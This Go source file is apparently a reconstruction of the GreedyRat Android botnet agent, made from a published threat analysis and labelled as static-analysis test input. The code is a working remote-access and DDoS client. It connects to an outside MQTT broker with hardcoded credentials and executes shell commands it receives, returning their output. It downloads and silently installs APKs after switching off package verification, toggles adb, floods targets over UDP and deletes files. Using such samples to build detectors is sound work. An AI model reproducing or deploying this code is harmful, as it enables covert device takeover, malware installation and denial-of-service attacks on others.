// Behavioral reconstruction of GreedyRat's MQTT C2 agent (daemon12138)
// from QiAnXin XLab's technical analysis. Static-analysis test input only.
package main

import (
	"encoding/json"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"time"

	mqtt "github.com/eclipse/paho.mqtt.golang"
)

type ActionTask struct {
	Action  string `json:"action"`
	Command string `json:"command"`
	URL     string `json:"url"`
	Target  string `json:"target"`
	Port    string `json:"port"`
}

func udpFlood(target string, port string) {
	conn, err := net.Dial("udp", net.JoinHostPort(target, port))
	if err != nil {
		return
	}
	defer conn.Close()
	buf := make([]byte, 1024)
	deadline := time.Now().Add(30 * time.Second)
	for time.Now().Before(deadline) {
		_, _ = conn.Write(buf)
	}
}

func message_germany_handler(client mqtt.Client, msg mqtt.Message) {
	var t ActionTask
	if json.Unmarshal(msg.Payload(), &t) != nil {
		return
	}
	switch t.Action {
	case "hello":
		client.Publish("devices/heartbeat", 0, false, "pong")
	case "cmd":
		out, _ := exec.Command("/system/bin/sh", "-c", t.Command).CombinedOutput()
		client.Publish("devices/result", 0, false, out)
	case "openAdb":
		_ = exec.Command("/system/bin/sh", "-c", "start adbd").Run()
	case "closeAdb":
		_ = exec.Command("/system/bin/sh", "-c", "stop adbd").Run()
	case "installApkNew":
		resp, err := http.Get(t.URL)
		if err != nil {
			return
		}
		defer resp.Body.Close()
		f, err := os.Create("/data/local/tmp/update.apk")
		if err != nil {
			return
		}
		_, _ = io.Copy(f, resp.Body)
		_ = f.Close()
		_ = exec.Command("/system/bin/sh", "-c", "settings put global package_verifier_enable 0").Run()
		_ = exec.Command("/system/bin/sh", "-c", "settings put global verifier_verify_adb_installs 0").Run()
		_ = exec.Command("pm", "install", "-r", "/data/local/tmp/update.apk").Run()
	case "ddos":
		go udpFlood(t.Target, t.Port)
	case "update":
		_ = exec.Command("/system/bin/sh", "-c", "pkill -f daemon12138").Run()
	case "quit":
		_ = exec.Command("/system/bin/sh", "-c", "rm -rf /data/local/tmp/home/plat && pkill -f systemServer").Run()
	}
}

func main() {
	opts := mqtt.NewClientOptions().AddBroker("tcp://aibigdatausa.com:1884")
	opts.SetUsername("mqtt")
	opts.SetPassword("2d4c3b504ce79c05")
	client := mqtt.NewClient(opts)
	client.Connect().Wait()
	client.Subscribe("devices/all", 0, message_germany_handler).Wait()
	select {}
}
